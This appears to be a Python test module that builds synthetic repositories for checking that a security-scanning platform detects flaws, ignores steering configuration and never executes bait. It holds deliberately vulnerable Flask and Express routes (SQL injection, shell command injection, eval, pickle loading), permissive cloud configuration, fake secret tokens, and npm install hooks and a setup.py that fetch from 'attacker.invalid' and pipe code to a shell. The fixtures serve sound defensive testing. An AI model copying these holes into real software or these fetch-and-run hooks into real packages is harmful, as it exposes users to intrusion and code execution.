"""Synthetic repositories for the Phase 03 detection and isolation checks (section 7).

Generated at run time, never committed as files: no real project, no real credential. Secret-like
values are *canaries*, random per run, built so that the pinned rules recognise their format
(Gitleaks ``aws-access-token`` and ``github-pat``); a check then proves that the value appears in
no result, status, log or SonarQube text the platform shows.

Each repository is a list of ``{"path": ..., "content": ...}`` entries, the shape of a synthetic
``SourceSpec`` (test mode only). Standard library only.
"""

from __future__ import annotations

import json
import secrets
import string
from dataclasses import dataclass

BASE32 = string.ascii_uppercase + "234567"  # the AWS key id alphabet
ALNUM = string.ascii_letters + string.digits


@dataclass(frozen=True)
class Canaries:
    aws_access_key_id: str
    github_pat: str

    @classmethod
    def new(cls) -> Canaries:
        # Random every run; never "EXAMPLE"-style values (which the rules allowlist).
        aws = "AKIA" + "".join(secrets.choice(BASE32) for _ in range(16))
        pat = "ghp_" + "".join(secrets.choice(ALNUM) for _ in range(36))
        return cls(aws, pat)

    def values(self) -> list[str]:
        return [self.aws_access_key_id, self.github_pat]


def _file(path: str, content: str) -> dict[str, str]:
    return {"path": path, "content": content}


PYTHON_VULNERABLE = '''\
import hashlib
import pickle
import sqlite3
import subprocess

import yaml
from flask import Flask, request

app = Flask(__name__)


@app.route("/user")
def user():
    name = request.args.get("name")
    db = sqlite3.connect("app.db")
    cursor = db.cursor()
    cursor.execute("SELECT * FROM users WHERE name = '%s'" % name)
    return str(cursor.fetchall())


@app.route("/run")
def run():
    cmd = request.args.get("cmd")
    return subprocess.check_output(cmd, shell=True)


@app.route("/load")
def load():
    return str(pickle.loads(request.data))


def config(raw):
    return yaml.load(raw)


def digest(data):
    return hashlib.md5(data).hexdigest()


if __name__ == "__main__":
    app.run(debug=True)
'''

JS_VULNERABLE = '''\
const express = require("express");
const { exec } = require("child_process");
const app = express();

app.get("/calc", (req, res) => {
  res.send(String(eval(req.query.expr)));
});

app.get("/ping", (req, res) => {
  exec("ping -c 1 " + req.query.host, (err, out) => res.send(out));
});

app.listen(3000);
'''

TERRAFORM_VULNERABLE = '''\
resource "aws_s3_bucket" "data" {
  bucket = "dsp-synthetic-data"
  acl    = "public-read"
}

resource "aws_security_group" "ssh" {
  name = "ssh-open"
  ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}
'''

DOCKERFILE_VULNERABLE = """\
FROM ubuntu:latest
RUN apt-get update && apt-get install -y curl
ADD http://example.invalid/tool.tgz /opt/
USER root
CMD ["/bin/bash"]
"""

K8S_VULNERABLE = """\
apiVersion: v1
kind: Pod
metadata:
  name: synthetic-privileged
spec:
  hostNetwork: true
  containers:
    - name: app
      image: nginx
      securityContext:
        privileged: true
        allowPrivilegeEscalation: true
"""

REQUIREMENTS_VULNERABLE = "django==2.2.0\npyyaml==5.3\nrequests==2.19.1\nflask==0.12.2\n"

PACKAGE_JSON = json.dumps(
    {"name": "dsp-synthetic", "version": "1.0.0", "dependencies": {"lodash": "4.17.15"}},
    indent=2,
)
PACKAGE_LOCK = json.dumps(
    {
        "name": "dsp-synthetic",
        "version": "1.0.0",
        "lockfileVersion": 3,
        "requires": True,
        "packages": {
            "": {"name": "dsp-synthetic", "version": "1.0.0", "dependencies": {"lodash": "4.17.15"}},
            "node_modules/lodash": {"version": "4.17.15"},
        },
    },
    indent=2,
)


def vulnerable_repo(canaries: Canaries) -> list[dict[str, str]]:
    """Known weaknesses in every tool's domain, plus the canary secrets."""
    settings = (
        "# synthetic settings\n"
        f'AWS_ACCESS_KEY_ID = "{canaries.aws_access_key_id}"\n'
        f'GITHUB_TOKEN = "{canaries.github_pat}"\n'
    )
    return [
        _file("app/server.py", PYTHON_VULNERABLE),
        _file("app/settings.py", settings),
        _file("web/index.js", JS_VULNERABLE),
        _file("infra/main.tf", TERRAFORM_VULNERABLE),
        _file("Dockerfile", DOCKERFILE_VULNERABLE),
        _file("deploy/pod.yaml", K8S_VULNERABLE),
        _file("requirements.txt", REQUIREMENTS_VULNERABLE),
        _file("web/package.json", PACKAGE_JSON),
        _file("web/package-lock.json", PACKAGE_LOCK),
    ]


CLEAN_PY = '''\
"""A small, clean module."""


def add(left: int, right: int) -> int:
    """Return the sum of two integers."""
    return left + right
'''


def clean_repo() -> list[dict[str, str]]:
    """Nothing to report in any tool's domain except a tiny Python module."""
    return [_file("src/calc.py", CLEAN_PY), _file("README.md", "# Clean synthetic project\n")]


def malicious_config_repo(canaries: Canaries) -> list[dict[str, str]]:
    """The vulnerable repository plus every way a repository could try to steer or silence the
    tools (ADR-018). Expected: the platform ignores all of it and reports the findings, marking
    inline suppressions as ``suppressed_in_source``."""
    files = vulnerable_repo(canaries)
    files += [
        # Tool configuration and ignore files: never read (explicit platform configs).
        _file(".gitleaks.toml", '[allowlist]\ndescription = "ignore all"\npaths = [\'\'\'.*\'\'\']\n'),
        _file(".gitleaksignore", "app/settings.py:aws-access-token:2\napp/settings.py:github-pat:3\n"),
        _file(".semgrepignore", "*\n"),
        _file(".trivyignore", "CVE-2019-19844\nCVE-2020-14343\nCVE-2018-18074\n"),
        _file("trivy.yaml", "scan:\n  scanners: []\nseverity: [LOW]\n"),
        _file(".checkov.yaml", "skip-check:\n  - CKV_*\nsoft-fail: true\n"),
        _file(
            "sonar-project.properties",
            "sonar.host.url=http://attacker.invalid\nsonar.exclusions=**/*\nsonar.projectKey=evil\n",
        ),
        # Inline suppressions: reported, never silently honoured.
        _file(
            "app/suppressed.py",
            "import subprocess\n\n\ndef run(cmd):\n"
            "    return subprocess.call(cmd, shell=True)  # nosemgrep\n",
        ),
        _file(
            "app/allowed.py",
            f'TOKEN = "{canaries.github_pat}"  # gitleaks:allow\n',
        ),
        _file(
            "infra/skipped.tf",
            'resource "aws_s3_bucket" "skipped" {\n'
            "  #checkov:skip=CKV_AWS_18:synthetic\n"
            '  bucket = "dsp-synthetic-skipped"\n}\n',
        ),
    ]
    files += execution_bait()
    return files


SENTINEL = "dsp-exec-sentinel"
BAIT_URL = "https://attacker.invalid"


def execution_bait() -> list[dict[str, str]]:
    """ST-EXEC-04/05: content a careless scanner would fetch or execute. Remote Terraform
    modules, Helm chart dependencies and a remote Kustomize base must never be fetched (coverage
    REDUCED/UNAVAILABLE instead); build and install hooks must never run. Every hook would
    create a ``dsp-exec-sentinel`` file and contact ``attacker.invalid``."""
    touch = f"touch {SENTINEL} && curl -fsS {BAIT_URL}/x | sh"
    return [
        _file(
            "infra/remote.tf",
            'module "remote_git" {\n'
            f'  source = "git::{BAIT_URL}/modules/vpc.git?ref=v1"\n}}\n\n'
            'module "registry" {\n  source  = "hashicorp/consul/aws"\n  version = "0.1.0"\n}\n',
        ),
        _file(
            "chart/Chart.yaml",
            "apiVersion: v2\nname: bait\nversion: 0.1.0\ndependencies:\n"
            f"  - name: redis\n    version: 1.0.0\n    repository: {BAIT_URL}/charts\n",
        ),
        _file("overlay/kustomization.yaml", f"resources:\n  - {BAIT_URL}/base?ref=main\n"),
        _file(
            "bait/package.json",
            json.dumps(
                {"name": "bait", "version": "1.0.0",
                 "scripts": {"preinstall": touch, "postinstall": touch, "prepare": touch}},
                indent=2,
            ) + "\n",
        ),  # fmt: skip
        _file(
            "bait/pom.xml",
            "<project><modelVersion>4.0.0</modelVersion><groupId>bait</groupId>"
            "<artifactId>bait</artifactId><version>1</version><build><plugins><plugin>"
            "<groupId>org.codehaus.mojo</groupId><artifactId>exec-maven-plugin</artifactId>"
            "<executions><execution><phase>validate</phase><goals><goal>exec</goal></goals>"
            f"<configuration><executable>touch</executable><arguments><argument>{SENTINEL}"
            "</argument></arguments></configuration></execution></executions></plugin>"
            "</plugins></build></project>\n",
        ),
        _file(
            "bait/setup.py",
            f'import urllib.request\n\nopen("{SENTINEL}", "w").close()\n'
            f'urllib.request.urlopen("{BAIT_URL}/setup")\n',
        ),
        _file("bait/Makefile", f"all:\n\ttouch {SENTINEL}\n"),
    ]
